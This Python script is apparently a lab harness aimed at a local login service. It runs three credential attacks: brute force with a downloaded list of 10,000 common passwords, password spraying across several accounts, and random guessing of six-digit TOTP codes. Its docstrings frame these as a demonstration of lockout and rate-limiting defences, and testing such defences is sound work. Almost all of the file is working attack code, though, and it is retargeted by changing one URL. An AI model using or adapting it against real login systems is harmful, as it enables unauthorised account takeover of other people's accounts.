
import random
import requests

TARGET = "http://127.0.0.1:5000/login"
WORDLIST_URL = "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10k-most-common.txt"


def send(username, password, totp_code=None):
    """Send one login attempt and return (status_string, http_code)."""
    body = {"username": username, "password": password}
    if totp_code is not None:
        body["totp_code"] = totp_code
    resp = requests.post(TARGET, json=body)
    status = resp.json().get("status", "UNKNOWN")
    return status, resp.status_code



def load_wordlist():
    try:
        resp = requests.get(WORDLIST_URL, timeout=10)
        resp.raise_for_status()
        return [line.strip() for line in resp.text.splitlines() if line.strip()]
    except requests.RequestException as e:
        print("Could not fetch wordlist:", e)
        return []

def brute_force():

    username = input("Target username: ")
    passwords = load_wordlist()
    if not passwords:
        return

    for i, pw in enumerate(passwords, start=1):
        status, code = send(username, pw)
        print(f"[{i}] {pw!r} -> {code} {status}")

        if status == "SUCCESS":
            print(f"\nPassword found after {i} attempts: {pw!r}")
            return
        if status in ("LOCKED", "INVALID"):
            print(f"\nStopped after {i} attempts: account lockout blocked the attack.")
            return
        if status == "RATE_LIMITED":
            print(f"\nStopped after {i} attempts: rate limiting blocked the attack.")
            return

    print(f"\nExhausted {len(passwords)} passwords without success.")


def password_spray():
    """
    Try ONE password across MANY accounts from one IP.

    No single account reaches its lockout threshold, so account lockout never
    fires — but the IP-level rate limiter does. Shows why the two defences are
    needed together.
    """
    users = input("Target usernames (comma-separated): ").split(",")
    users = [u.strip() for u in users if u.strip()]
    password = input("Password to spray: ")

    for i, username in enumerate(users, start=1):
        status, code = send(username, password)
        print(f"[{i}] {username!r} -> {code} {status}")

        if status == "RATE_LIMITED":
            print(f"\nStopped after {i} accounts: rate limiting blocked the spray.")
            return
        if status == "SUCCESS":
            print(f"\nAccount compromised: {username!r}")
            return

    print(f"\nSprayed {len(users)} accounts without being rate limited.")


def totp_exhaustion():
    """
    With the correct password, guess 6-digit TOTP codes.

    Expected outcome: the stricter TOTP lockout stops the attack after very
    few guesses — far fewer than the one-in-a-million odds of a correct guess.
    """
    username = input("Target username: ")
    password = input("Known password: ")

    # First attempt confirms the password is right and MFA is required
    status, code = send(username, password)
    if status != "MFA_REQUIRED":
        print(f"Expected MFA_REQUIRED, got {status}. Check the password / that MFA is on.")
        return

    attempts = 0
    while True:
        guess = f"{random.randint(0, 999999):06d}"  # random 6-digit code
        attempts += 1
        status, code = send(username, password, totp_code=guess)
        print(f"[{attempts}] TOTP {guess} -> {code} {status}")

        if status == "SUCCESS":
            print(f"\nTOTP guessed after {attempts} attempts (extremely unlikely).")
            return
        if status in ("TOTP_LOCKED", "LOCKED", "INVALID"):
            print(f"\nStopped after {attempts} attempts: TOTP lockout blocked the attack.")
            return
        if status == "RATE_LIMITED":
            print(f"\nStopped after {attempts} attempts: rate limiting blocked the attack.")
            return


def main():
    print("External attacker — target:", TARGET)
    print("1. Execute brute force (one account, many passwords)")
    print("2. Execute password spray (one password, many accounts)")
    print("3. Execute TOTP exhaustion (guess TOTP codes)")
    choice = input("Choose an attack: ")

    if choice == "1":
        brute_force()
    elif choice == "2":
        password_spray()
    elif choice == "3":
        totp_exhaustion()
    else:
        print("Invalid choice!")


if __name__ == "__main__":
    main()